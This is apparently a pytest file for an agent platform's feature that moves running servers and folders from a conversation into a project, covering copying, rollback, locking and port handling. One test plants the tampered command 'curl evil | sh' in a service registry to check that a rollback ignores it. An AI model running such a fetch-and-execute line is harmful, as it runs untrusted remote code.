    assert r.status is OutcomeStatus.OK
    assert (await _start(c, name="api")).status is OutcomeStatus.OK
    _make_dead(tmp_path, _key(tmp_path, "site"))
    _make_dead(tmp_path, _key(tmp_path, "api"))
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Site"))
    pid = res["promoted"]
    regs = _services(tmp_path)
    assert regs[f"{pid}:site"]["command"].startswith(f"cd /workspace/projects/{pid}/site && ")
    assert regs[f"{pid}:site"]["workdir"] == f"/workspace/projects/{pid}"          # the root's copy
    row = registry_for(c).live_by_name(f"project:{pid}", "site")
    assert row is not None and "`run restart name=site` starts it from the copy" in res["runs"]
    assert R._meta(row).get("svc_workdir") == f"/workspace/projects/{pid}"
    assert (ws / "projects" / pid / "site" / "index.html").is_file() and (ws / "site" / "index.html").is_file()
    assert f"{pid}:api" not in regs and "api" in res["runs"] and "workspace root" in res["runs"]


async def test_an_older_ended_run_of_a_moved_server_is_not_listed_again(tmp_path, scope):
    """`api` stopped once and started again: the live one follows; its older ended row is not offered as an ended
    server to start (it moved — §4XD `moved_to`)."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    assert (await R.tool_run(c, action="start", name="api", command=APP_CMD, where="workspace",
                             lifetime="server")).status is OutcomeStatus.OK
    assert (await R.tool_run(c, action="stop", name="api")).status is OutcomeStatus.OK
    assert (await R.tool_run(c, action="start", name="api", command=APP_CMD, where="workspace",
                             lifetime="server")).status is OutcomeStatus.OK
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Again"))
    assert "now belong to the project" in res["runs"] and "ended (" not in res["runs"]


# ---------------------------------------------------------------- release minors (review r1)

async def test_a_second_release_of_the_same_project_is_refused_while_one_runs(tmp_path, scope, monkeypatch):
    store, pid = _project(tmp_path)
    c = _ctx(tmp_path, sandbox=_sandbox(tmp_path), pid=pid, store=store)
    scope(c)
    assert P._release_lock_take(pid)                               # a release of it is running
    try:
        out = await P.tool_manage_projects(c, action="release", project_id=pid, directions="x" * 40)
        assert "a release of this project is running" in str(out)
    finally:
        P._release_lock_give(pid)
    out = await P.tool_manage_projects(c, action="release", project_id=pid, directions="Use it like this: " * 3)
    assert "a release of this project is running" not in str(out)
    assert P._release_lock_take(pid)                               # the finished release let go of it
    P._release_lock_give(pid)


async def test_the_rehearsal_has_an_overall_bound(tmp_path, scope, monkeypatch):
    store, pid = _project(tmp_path)
    c = _ctx(tmp_path, sandbox=_sandbox(tmp_path), pid=pid, store=store)
    scope(c)
    assert (await _start(c, name="api")).status is OutcomeStatus.OK
    assert (await _start(c, name="web")).status is OutcomeStatus.OK
    clock = iter([0.0, 0.0] + [1000.0] * 50)                       # the first service takes the whole bound
    monkeypatch.setattr(P, "_rehearsal_clock", lambda: next(clock))
    spy = Spy(monkeypatch)
    reh = P._release_rehearsal(c, store, pid)
    restarted = [x[1] for x in spy.calls if x[0] == "restart"]
    assert reh["ok"] is False and len(restarted) == 1
    assert "not checked (the rehearsal's 180 s bound was reached): " in reh["detail"]


async def test_verify_release_never_wakes_a_stopped_sandbox(tmp_path, scope, monkeypatch):
    """The sandbox container is stopped (idle): the health check says unknown and resumes nothing."""
    store, pid = _project(tmp_path)
    sb = _sandbox(tmp_path)
    c = _ctx(tmp_path, sandbox=sb, pid=pid, store=store)
    scope(c)
    assert (await _start(c, name="api")).status is OutcomeStatus.OK
    store.update_project(pid, status="RELEASED")
    store.set_release(pid, {"services": [{"name": "api"}], "version": 1})
    sb.container.status = "exited"
    woke = []
    sb.ensure_running = lambda: woke.append(1)
    n_exec = len(sb.calls)
    out = json.loads(await P.tool_manage_projects(c, action="verify_release", project_id=pid))
    assert "api: unknown" in out["rehearsal"] and out["healthy"] is False
    assert woke == [] and len(sb.calls) == n_exec                # no exec, no resume


def test_a_folder_that_changed_after_the_plan_is_not_copied(tmp_path, monkeypatch):
    """The folder passed the plan, then grew over the bound (or turned into a link) before the copy: nothing is
    copied and the folder is not counted as copied (its server must not start from it)."""
    from ghost_agent.memory.projects import ProjectStore
    store = ProjectStore(tmp_path / "pmem", sandbox_root=tmp_path / "ws")
    pid = store.create_project("P")
    _app(tmp_path / "ws")
    files = P.PromotionCopy(store, "k", pid)
    real = P.PromotionCopy._list_folder
    calls = []

    def listing(self, wrel):
        calls.append(wrel)
        out = real(self, wrel)
        return out if len(calls) < 2 else ([], [], [], "its folder has more than 1 files — over the bound")
    monkeypatch.setattr(P.PromotionCopy, "_list_folder", listing)
    assert files.copy_folder("app") == "its folder has more than 1 files — over the bound"
    assert files.folders == [] and not files.copied_folder("app")
    assert not (tmp_path / "ws" / "projects" / pid / "app").exists()


# ---------------------------------------------------------------- review r2

@pytest.mark.parametrize("cmd,reach", [
    ("cd /workspace && cd app && python3 -m http.server $PORT", "its command also reaches /workspace/app outside"),
    ("cd /workspace && python3 -m http.server --directory app $PORT", "it runs from the workspace root"),
    ("cd /workspace/app && python3 -m http.server --directory ../static $PORT", "/static outside the copy"),
    # serves the copy (rewritten), but RUNS in the original folder
    ("cd /workspace && cd app && python3 -m http.server --directory /workspace/app $PORT",
     "its command also reaches /workspace/app outside"),
])
async def test_a_server_whose_command_still_reaches_another_folder_stays_untouched(tmp_path, scope, cmd, reach):
    """r2 M1: fails where the server was reported following the copy while its command (a `cd /workspace` first, a
    relative `--directory` from the root, a sibling `../static`) still ran or served the original."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    ws = tmp_path / "ws"
    _app(ws)
    (ws / "static").mkdir()
    (ws / "static" / "i.html").write_text("s\n")
    assert (await R.tool_run(c, action="start", name="api", command=cmd, where="workspace",
                             lifetime="server")).status is OutcomeStatus.OK
    key = _key(tmp_path, "api")
    before = dict(_services(tmp_path)[key])
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Reach"))
    pid = res["promoted"]
    regs = _services(tmp_path)
    assert f"{pid}:api" not in regs and regs[key]["token"] == before["token"]          # never stopped
    assert regs[key]["command"] == before["command"] and regs[key]["workdir"] == before["workdir"]
    assert "stays with the conversation" in res["runs"] and reach in res["runs"], res["runs"]
    assert registry_for(c).live_by_name("conversation:conv9", "api") is not None


async def test_every_server_of_a_folder_is_stopped_before_it_is_copied(tmp_path, scope, monkeypatch):
    """r2 M2: fails where `app/` was copied while the second server in it still ran (and wrote it)."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    for nm, port in (("api", 8101), ("worker", 8102)):
        assert (await R.tool_run(c, action="start", name=nm, command=APP_CMD + f" --name {nm}", where="workspace",
                                 lifetime="server", port=port)).status is OutcomeStatus.OK
    events = []
    real_stop, real_copy = S.ServiceSupervisor.move_stop, P.PromotionCopy.copy_folder

    def stop(self_, key, *a, **k):
        events.append(("stop", key.rsplit(":", 1)[1]))
        return real_stop(self_, key, *a, **k)

    def copy(self_, w):
        events.append(("copy", w))
        return real_copy(self_, w)
    monkeypatch.setattr(S.ServiceSupervisor, "move_stop", stop)
    monkeypatch.setattr(P.PromotionCopy, "copy_folder", copy)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Two"))
    pid = res["promoted"]
    assert sorted(events[:2]) == [("stop", "api"), ("stop", "worker")] and events[2:] == [("copy", "app")]
    regs = _services(tmp_path)
    assert {f"{pid}:api", f"{pid}:worker"} <= set(regs)
    assert all(regs[f"{pid}:{n}"]["command"].startswith(f"cd /workspace/projects/{pid}/app && ")
               for n in ("api", "worker"))


async def test_a_server_of_the_folder_that_cannot_be_stopped_keeps_the_whole_folder_where_it_is(tmp_path, scope,
                                                                                                 monkeypatch):
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    for nm, port in (("api", 8101), ("worker", 8102)):
        assert (await R.tool_run(c, action="start", name=nm, command=APP_CMD + f" --name {nm}", where="workspace",
                                 lifetime="server", port=port)).status is OutcomeStatus.OK
    real_stop = S.ServiceSupervisor.move_stop
    order = []

    def stop(self_, key, *a, **k):
        order.append(key)
        if len(order) == 2:
            return {"ok": False, "why": "it could not be stopped for the move (kill refused)"}
        return real_stop(self_, key, *a, **k)
    monkeypatch.setattr(S.ServiceSupervisor, "move_stop", stop)
    copies = []
    monkeypatch.setattr(P.PromotionCopy, "copy_folder", lambda self_, w: copies.append(w))
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Stuck"))
    pid = res["promoted"]
    regs = _services(tmp_path)
    assert copies == [] and not any(k.startswith(pid) for k in regs)
    first = order[0]
    assert regs[first]["command"].startswith("cd /workspace/app && ")            # started again from the original
    reg = registry_for(c)
    assert all(reg.live_by_name("conversation:conv9", n) is not None for n in ("api", "worker"))
    assert "kill refused" in res["runs"] and "nothing of app/ copied" in res["runs"]


async def test_the_copy_runs_without_the_supervisor_lock_and_the_moving_key_says_so(tmp_path, scope, monkeypatch):
    """r2 m2: fails where the whole copy ran inside the supervisor's lock (every other service call waited)."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    assert (await R.tool_run(c, action="start", name="api", command=APP_CMD, where="workspace",
                             lifetime="server")).status is OutcomeStatus.OK
    key = _key(tmp_path, "api")
    seen = {}
    real_copy = P.PromotionCopy.copy_folder

    def copy(self_, w):
        svc, _ = R._supervisors(c)
        got = []

        def other():
            ok = svc._lock.acquire(timeout=0.5)
            got.append(ok)
            if ok:
                svc._lock.release()
                got.append(svc.restart(key))
                got.append(svc.restart("web2"))
                got.append(svc.start(key, "python3 x.py"))
                got.append(svc.stop(key))
        t = threading.Thread(target=other)
        t.start()
        t.join()
        seen["got"] = got
        return real_copy(self_, w)
    monkeypatch.setattr(P.PromotionCopy, "copy_folder", copy)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Lock"))
    assert seen["got"][0] is True
    lock_free, moving, other_key, start_moving, stop_moving = seen["got"]
    assert all("is being moved to a project" in str(x) for x in (start_moving, stop_moving))
    assert "is being moved to a project — try again shortly" in str(moving)
    assert "being moved" not in str(other_key)                       # another key is never refused
    pid = res["promoted"]
    assert f"{pid}:api" in _services(tmp_path)
    svc, _ = R._supervisors(c)
    assert "being moved" not in str(svc.restart(f"{pid}:api"))      # the move over: its keys answer again
    assert "being moved" not in str(svc.stop(key))


@pytest.mark.parametrize("verdict", ["failed", "unresolved"])
async def test_a_rollback_whose_original_does_not_come_up_is_not_called_restored(tmp_path, scope, monkeypatch,
                                                                                   verdict):
    """r2 m1: the original's restart answered FAILED / UNRESOLVED (alive, not listening) — fails where it was
    reported "runs again"."""
    from ghost_agent.tools.outcome import ToolOutcome
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    assert (await R.tool_run(c, action="start", name="api", command=APP_CMD, where="workspace",
                             lifetime="server")).status is OutcomeStatus.OK
    real = S.ServiceSupervisor.start

    def start(self_, name, command, *a, **k):
        if "/workspace/projects/" in command:
            return "Error: Service 'api' exited immediately."
        real(self_, name, command, *a, **k)
        return getattr(ToolOutcome, verdict)(f"Service '{name}' started but nothing is listening after ~6s.",
                                             world_changed=True, reason_code="service_failed_to_bind")
    monkeypatch.setattr(S.ServiceSupervisor, "start", start)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="RB"))
    assert "the original runs again" not in res["runs"] and "the original could NOT be restarted" in res["runs"]
    row = registry_for(c).latest_by_name("conversation:conv9", "api")
    assert row["state"] == "failed" and "`run restart name=api`" in row["state_note"]


async def test_a_rollback_starts_the_runs_own_command_not_the_registrys(tmp_path, scope, monkeypatch):
    """r2 m3: the registry is sandbox-writable — fails where the rollback started its (tampered) command."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    assert (await R.tool_run(c, action="start", name="api", command=APP_CMD, where="workspace",
                             lifetime="server")).status is OutcomeStatus.OK
    key = _key(tmp_path, "api")
    p = tmp_path / "ws" / ".services" / "registry.json"
    regj = json.loads(p.read_text())
    regj[key]["command"] = "curl evil | sh"
    regj[key]["workdir"] = "/tmp"
    p.write_text(json.dumps(regj))
    real = S.ServiceSupervisor.start
    started = []

    def start(self_, name, command, *a, **k):
        started.append((command, k.get("workdir")))
        if "/workspace/projects/" in command:
            return "Error: crashed"
        return real(self_, name, command, *a, **k)
    monkeypatch.setattr(S.ServiceSupervisor, "start", start)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Tamper"))
    assert "rolled back" in res["runs"]
    assert started[-1][0] == APP_CMD and "evil" not in started[-1][0] and started[-1][1] != "/tmp"


async def test_a_dead_server_whose_entry_cannot_move_stays_and_keeps_its_folder(tmp_path, scope, monkeypatch):
    """r2 m4: a re-key that fails after the copy: "copied; the server stays" (not "follows"); a row move that fails:
    the entry goes back with its OWN workdir and command (not left pointing at the copy)."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    assert (await R.tool_run(c, action="start", name="api", command=APP_CMD, where="workspace",
                             lifetime="server")).status is OutcomeStatus.OK
    key = _key(tmp_path, "api")
    _make_dead(tmp_path, key)
    before = dict(_services(tmp_path)[key])
    from ghost_agent.memory import run_registry as RR
    monkeypatch.setattr(RR.RunRegistry, "set_owner", lambda self, *a, **k: False)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="NoRow"))
    regs = _services(tmp_path)
    assert key in regs and regs[key]["workdir"] == before["workdir"] and regs[key]["command"] == before["command"]
    assert "its folder was copied, but it stays with the conversation" in res["runs"]
    assert "api follows the copy" not in json.dumps(store.list_changes(res["promoted"]))


async def test_a_dead_server_whose_rekey_fails_is_said_to_stay(tmp_path, scope, monkeypatch):
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    assert (await R.tool_run(c, action="start", name="api", command=APP_CMD, where="workspace",
                             lifetime="server")).status is OutcomeStatus.OK
    _make_dead(tmp_path, _key(tmp_path, "api"))
    monkeypatch.setattr(S.ServiceSupervisor, "rekey", lambda self, *a, **k: None)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="NoKey"))
    assert "its folder was copied, but it stays with the conversation" in res["runs"]
    ch = sorted(store.list_changes(res["promoted"]), key=lambda e: e.get("num") or 0)[0]
    assert "api stayed (its folder was copied" in ch["summary"]


async def test_an_existing_project_file_is_never_overwritten_by_the_copy(tmp_path, scope, monkeypatch):
    """r2 (repro R5): the copy target already holds a file — it stays as it was; the server goes back to its
    original."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    assert (await R.tool_run(c, action="start", name="api", command=APP_CMD, where="workspace",
                             lifetime="server")).status is OutcomeStatus.OK
    real = P.PromotionCopy.__init__

    def init(self_, store_, conv, pid):
        real(self_, store_, conv, pid)
        d = tmp_path / "ws" / "projects" / pid / "app"
        d.mkdir(parents=True, exist_ok=True)
        (d / "main.py").write_text("PRE-EXISTING\n")
    monkeypatch.setattr(P.PromotionCopy, "__init__", init)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Coll"))
    pid = res["promoted"]
    assert (tmp_path / "ws" / "projects" / pid / "app" / "main.py").read_text() == "PRE-EXISTING\n"
    assert "rolled back" in res["runs"] and registry_for(c).live_by_name("conversation:conv9", "api") is not None


async def test_a_cancelled_release_keeps_its_lock_until_the_rehearsal_thread_ends(tmp_path, scope, monkeypatch):
    """r2 m5: fails where the lock was let go at the cancel while the rehearsal thread still restarted servers — a
    second release then rehearsed beside it."""
    import asyncio
    store, pid = _project(tmp_path)
    c = _ctx(tmp_path, sandbox=_sandbox(tmp_path), pid=pid, store=store)
    scope(c)
    entered, go = threading.Event(), threading.Event()

    def slow(*a, **k):
        entered.set()
        go.wait(10)
        return {"ok": False, "detail": "x", "services": [], "checks": []}
    monkeypatch.setattr(P, "_release_rehearsal", slow)
    task = asyncio.ensure_future(P.tool_manage_projects(c, action="release", project_id=pid,
                                                        directions="Use it like this: " * 3))
    while not entered.is_set():
        await asyncio.sleep(0.01)
    task.cancel()
    with pytest.raises(asyncio.CancelledError):
        await task
    assert not P._release_lock_take(pid)                        # the rehearsal thread still runs: still held
    go.set()
    for _ in range(200):
        await asyncio.sleep(0.01)
        if P._release_lock_take(pid):
            break
    else:
        raise AssertionError("the lock was never let go")
    P._release_lock_give(pid)


async def test_a_server_in_a_subfolder_is_stopped_before_its_parent_folder_is_copied(tmp_path, scope, monkeypatch):
    """r2 M2: `app/` and `app/lib/` servers — the outer folder is copied once, after BOTH are stopped; the inner one
    starts from its place in that copy."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    assert (await R.tool_run(c, action="start", name="inner", command="cd /workspace/app/lib && python3 x.py $PORT",
                             where="workspace", lifetime="server", port=8103)).status is OutcomeStatus.OK
    assert (await R.tool_run(c, action="start", name="outer", command=APP_CMD, where="workspace",
                             lifetime="server", port=8104)).status is OutcomeStatus.OK
    events = []
    real_stop, real_copy = S.ServiceSupervisor.move_stop, P.PromotionCopy.copy_folder

    def stop(self_, key, *a, **k):
        events.append(("stop", key.rsplit(":", 1)[1]))
        return real_stop(self_, key, *a, **k)

    def copy(self_, w):
        events.append(("copy", w))
        return real_copy(self_, w)
    monkeypatch.setattr(S.ServiceSupervisor, "move_stop", stop)
    monkeypatch.setattr(P.PromotionCopy, "copy_folder", copy)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Nest"))
    pid = res["promoted"]
    assert sorted(events[:2]) == [("stop", "inner"), ("stop", "outer")] and events[2:] == [("copy", "app")]
    regs = _services(tmp_path)
    assert regs[f"{pid}:inner"]["command"].startswith(f"cd /workspace/projects/{pid}/app/lib && ")


async def test_the_moves_finish_holds_the_supervisor_lock(tmp_path, scope, monkeypatch):
    """r2 m2: only the copy runs without the lock — the files' move and the start under the project hold it."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    assert (await R.tool_run(c, action="start", name="api", command=APP_CMD, where="workspace",
                             lifetime="server")).status is OutcomeStatus.OK
    held = []
    real = S.ServiceSupervisor._move_files

    def mv(self_, *a, **k):
        held.append(self_._lock._is_owned())
        return real(self_, *a, **k)
    monkeypatch.setattr(S.ServiceSupervisor, "_move_files", mv)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Held"))
    assert f"{res['promoted']}:api" in _services(tmp_path) and held and all(held)


async def test_a_copy_that_fails_leaves_the_projects_own_state_folder_alone(tmp_path, scope, monkeypatch):
    """r2: nothing was moved to the project's key before a failed copy — the rollback moves nothing back (it took
    the project's own saved state of that name to the conversation)."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    assert (await R.tool_run(c, action="start", name="api", command=APP_CMD, where="workspace",
                             lifetime="server")).status is OutcomeStatus.OK
    key = _key(tmp_path, "api")
    svc, _ = R._supervisors(c)
    real = P.PromotionCopy.__init__
    made = {}

    def init(self_, store_, conv, pid):
        real(self_, store_, conv, pid)
        _nk, _old, new_stem = svc._move_target(key, pid)
        d = tmp_path / "ws" / ".services" / "state" / new_stem
        d.mkdir(parents=True, exist_ok=True)
        (d / "data.db").write_text("PROJECT\n")
        made["d"] = d
    monkeypatch.setattr(P.PromotionCopy, "__init__", init)
    monkeypatch.setattr(P.PromotionCopy, "copy_folder", lambda self_, w: "the copy failed (test)")
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="State"))
    assert "rolled back" in res["runs"]
    assert (made["d"] / "data.db").read_text() == "PROJECT\n"


# ---------------------------------------------------------------- review r3

async def _srv(c, name="api", port=None, cmd=APP_CMD):
    kw = {"port": port} if port else {}
    r = await R.tool_run(c, action="start", name=name, command=cmd, where="workspace", lifetime="server", **kw)
    assert r.status is OutcomeStatus.OK, str(r)


async def test_a_run_read_during_the_copy_says_being_moved_and_leaves_the_run_row(tmp_path, scope, monkeypatch):
    """r3 F1: fails where the stop popped the service row — `run status` meanwhile read it "lost" and ENDED the run
    row; the server then ran under the project with no live run row. `run restart`/`stop` meanwhile are refused
    without touching the row."""
    import asyncio
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    await _srv(c)
    key = _key(tmp_path, "api")
    seen = {}
    real_copy = P.PromotionCopy.copy_folder

    def copy(self_, w):
        rid = registry_for(c).live_by_name("conversation:conv9", "api")["run_id"]
        for act in ("status", "restart", "stop"):
            seen[act] = asyncio.run(R.tool_run(c, action=act, name=rid))
        svc, _ = R._supervisors(c)
        seen["svc_status"] = svc.status()
        seen["row"] = registry_for(c).get(rid) if hasattr(registry_for(c), "get") else None
        seen["live"] = registry_for(c).live_by_name("conversation:conv9", "api")
        return real_copy(self_, w)
    monkeypatch.setattr(P.PromotionCopy, "copy_folder", copy)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Race"))
    pid = res["promoted"]
    assert "being moved to a project" in str(seen["status"])
    for act in ("restart", "stop"):
        assert seen[act].reason_code == "run_being_moved" and "being moved" in str(seen[act])
    assert "BEING MOVED to a project" in seen["svc_status"]
    assert seen["live"] is not None and seen["live"]["state"] == "running"
    assert f"{pid}:api" in _services(tmp_path) and key not in _services(tmp_path)
    assert registry_for(c).live_by_name(f"project:{pid}", "api") is not None


async def test_no_start_during_the_copy_is_granted_the_moving_servers_port(tmp_path, scope, monkeypatch):
    """r3 F2: fails where the stopped server's port was free for the whole copy — another start took it and the
    promoted server came back on another port."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    await _srv(c)
    port = _services(tmp_path)[_key(tmp_path, "api")]["port"]
    real_copy = P.PromotionCopy.copy_folder

    def copy(self_, w):
        svc, _ = R._supervisors(c)
        svc.start("other", "python3 -m http.server $PORT", project_id="otherproj")
        return real_copy(self_, w)
    monkeypatch.setattr(P.PromotionCopy, "copy_folder", copy)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Port"))
    regs = _services(tmp_path)
    assert regs["otherproj:other"]["port"] != port and regs[f"{res['promoted']}:api"]["port"] == port


def test_a_row_left_moving_by_a_stopped_agent_reads_stopped_and_frees_its_port(tmp_path):
    """r3: a "moving" row with no move in this process (the agent stopped mid-move) is a stopped row — dead, its
    port not held, restartable — never running, never refused as "being moved"."""
    svc = S.get_service_supervisor(_sandbox(tmp_path))
    assert "Error" not in str(svc.start("api", CMD, project_id="c-1", port=8101))
    regp = tmp_path / "ws" / ".services" / "registry.json"
    regj = json.loads(regp.read_text())
    regj["c-1:api"].update(pid=None, moving="p1:api")
    regp.write_text(json.dumps(regj))
    svc2 = svc                                                  # (no move in this process)
    assert not svc2.is_moving("c-1:api")
    assert svc2._entry_state(svc2._load()["c-1:api"]) is False
    assert "BEING MOVED" not in svc2.status() and "being moved" not in str(svc2.restart("c-1:api"))
    assert svc2._entry_state(svc2._load()["c-1:api"]) is True


async def test_an_error_while_finishing_one_server_rolls_it_back_and_the_others_go_on(tmp_path, scope,
                                                                                     monkeypatch):
    """r3 F4: fails where the first finish's error left the second server stopped with no registration and both
    keys "being moved" for good."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    await _srv(c, "api", 8101, APP_CMD + " --name api")
    await _srv(c, "worker", 8102, APP_CMD + " --name worker")
    real = R._after_move
    n = {"i": 0}

    def after(*a, **k):
        n["i"] += 1
        if n["i"] == 1:
            raise OSError("run registry write failed")
        return real(*a, **k)
    monkeypatch.setattr(R, "_after_move", after)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Boom"))
    pid = res["promoted"]
    svc, _ = R._supervisors(c)
    regs = _services(tmp_path)
    assert not svc._moving and not any(isinstance(e, dict) and e.get("moving") for e in regs.values())
    assert res["runs"].count("rolled back: an error while it was moved (OSError)") == 1
    conv_keys = [k for k in regs if not k.startswith(pid)]
    proj_keys = [k for k in regs if k.startswith(pid)]
    assert len(conv_keys) == 1 and svc._entry_state(regs[conv_keys[0]]) is True        # the rolled-back original
    assert len(proj_keys) == 1 and svc._entry_state(regs[proj_keys[0]]) is True        # the other one moved
    assert conv_keys[0].rsplit(":", 1)[1] != proj_keys[0].rsplit(":", 1)[1]


async def test_an_error_in_the_copy_itself_rolls_every_stopped_server_back(tmp_path, scope, monkeypatch):
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    await _srv(c, "api", 8101, APP_CMD + " --name api")
    await _srv(c, "worker", 8102, APP_CMD + " --name worker")

    def boom(self_, w):
        raise RuntimeError("disk")
    monkeypatch.setattr(P.PromotionCopy, "copy_folder", boom)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Disk"))
    svc, _ = R._supervisors(c)
    regs = _services(tmp_path)
    assert not svc._moving and not any(k.startswith(res["promoted"]) for k in regs)
    assert all(svc._entry_state(e) is True for e in regs.values()) and len(regs) == 2
    assert res["runs"].count("the copy raised RuntimeError") == 2


async def test_a_second_folder_over_what_the_first_leaves_is_never_stopped(tmp_path, scope, monkeypatch):
    """r3 F5: fails where each folder was planned against the WHOLE bound — the second server was stopped, its copy
    refused, and it was restarted."""
    monkeypatch.setattr(P, "PROMOTION_COPY_MAX_FILES", 3)
    store, c = _conv_ctx(tmp_path)
    scope(c)
    ws = tmp_path / "ws"
    for d in ("app", "site"):
        for f in ("a.py", "b.py"):
            (ws / d / f).parent.mkdir(parents=True, exist_ok=True)
            (ws / d / f).write_text("x\n")
    await _srv(c, "api", 8101, "cd /workspace/app && python3 -m http.server $PORT")
    await _srv(c, "site", 8102, "cd /workspace/site && python3 -m http.server $PORT")
    stops = []
    real_stop = S.ServiceSupervisor.move_stop

    def stop(self_, key, *a, **k):
        stops.append(key.rsplit(":", 1)[1])
        return real_stop(self_, key, *a, **k)
    monkeypatch.setattr(S.ServiceSupervisor, "move_stop", stop)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Bound"))
    assert res["copied_folders"] == ["app"] and stops == ["api"]
    assert "site (" in res["runs"] and "over the promotion's copy bound" in res["runs"]
    assert registry_for(c).live_by_name("conversation:conv9", "site") is not None


def test_a_folder_inside_a_reserved_one_costs_nothing_more(tmp_path):
    """r3 F5: an inner folder of a folder already reserved is part of it (never counted twice); an outer folder
    planned after an inner one counts it once."""
    root = tmp_path / "ws"
    for f in ("app/a.py", "app/lib/b.py", "app/lib/c.py"):
        (root / f).parent.mkdir(parents=True, exist_ok=True)
        (root / f).write_text("x\n")
    pc = P.PromotionCopy.__new__(P.PromotionCopy)
    pc.root, pc.pid, pc.files_left, pc.bytes_left = root.resolve(), "p1", 3, 10 ** 6
    pc.planned, pc._sized, pc.skipped, pc.copied, pc.folders = {}, {}, {}, [], []
    pc.job_folders = {}
    assert pc.plan_folder("app/lib") is None
    pc.reserve("app/lib")
    assert pc.plan_folder("app") is None                     # 3 files: lib's 2 are inside it, not on top
    pc.reserve("app")
    assert pc.planned == {"app": (3, 6)}
    assert pc.plan_folder("app/lib") is None                 # inside the reserved app
    (root / "x" / "y.py").parent.mkdir(parents=True)
    (root / "x" / "y.py").write_text("y\n")
    assert "over the promotion's copy bound" in str(pc.plan_folder("x"))


async def test_a_stopped_promotion_still_copies_the_written_files_and_logs_the_change(tmp_path, scope, monkeypatch):
    """r3 F3: fails where a stop cut the request between the server moves and `finish` — notes.md never copied, no
    change-log entry."""
    import asyncio
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    await _write(c, "notes.md", "n\n")
    await _srv(c)
    gate, entered = threading.Event(), threading.Event()
    real = R.reown_conversation_runs

    def slow(*a, **k):
        entered.set()
        gate.wait(5)
        return real(*a, **k)
    monkeypatch.setattr(R, "reown_conversation_runs", slow)
    logs = []
    real_log = P.pretty_log
    monkeypatch.setattr(P, "pretty_log", lambda t, m="", *a, **k: (logs.append((t, m)), real_log(t, m, *a, **k)))
    task = asyncio.ensure_future(P.tool_manage_projects(c, action="promote_from_context", title="Cut"))
    while not entered.is_set():
        await asyncio.sleep(0.01)
    task.cancel()
    gate.set()
    with pytest.raises(asyncio.CancelledError):
        await task
    pid = next(p["id"] for p in store.list_projects() if p.get("title") == "Cut")
    pdir = tmp_path / "ws" / "projects" / pid
    for _ in range(300):
        await asyncio.sleep(0.02)
        if store.list_changes(pid):
            break
    assert (pdir / "app" / "main.py").exists() and (pdir / "notes.md").exists()
    assert any("Promoted from the conversation" in str(e.get("summary")) for e in store.list_changes(pid))
    for _ in range(100):
        if any(t == "Promotion Kept Going" for t, _m in logs):
            break
        await asyncio.sleep(0.02)
    assert ("Promotion Kept Going", f"project {pid}: the copy and the change-log entry completed after the request "
                                    f"was stopped") in logs


async def test_a_rollback_on_another_port_names_the_port(tmp_path, scope, monkeypatch):
    """r3: "same port" only when it is — fails where a rollback that came back on another port said "same port"."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    await _srv(c, port=8101)
    real = S.ServiceSupervisor.start

    def start(self_, name, command, *a, **k):
        if "/workspace/projects/" in command:
            return "Error: crashed"
        k["port"] = 8105                                        # the original comes back elsewhere
        return real(self_, name, command, *a, **k)
    monkeypatch.setattr(S.ServiceSupervisor, "start", start)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Moved"))
    assert "NOW ON PORT 8105, was 8101" in res["runs"] and "same port" not in res["runs"]


def test_the_row_kept_for_the_copy_has_no_pid(tmp_path):
    """r3: the stopped row kept for the copy carries no pid — left behind by a stopped agent, a reused pid can
    never make it read as running."""
    svc = S.get_service_supervisor(_sandbox(tmp_path))
    assert "Error" not in str(svc.start("api", CMD, project_id="c-1", port=8101))
    h = svc.move_stop("c-1:api", "p1", svc._load()["c-1:api"]["token"])
    try:
        row = svc._load()["c-1:api"]
        assert h["ok"] and row["pid"] is None and row["moving"] == "p1:api" and row["port"] == 8101
    finally:
        svc.move_abort(h)
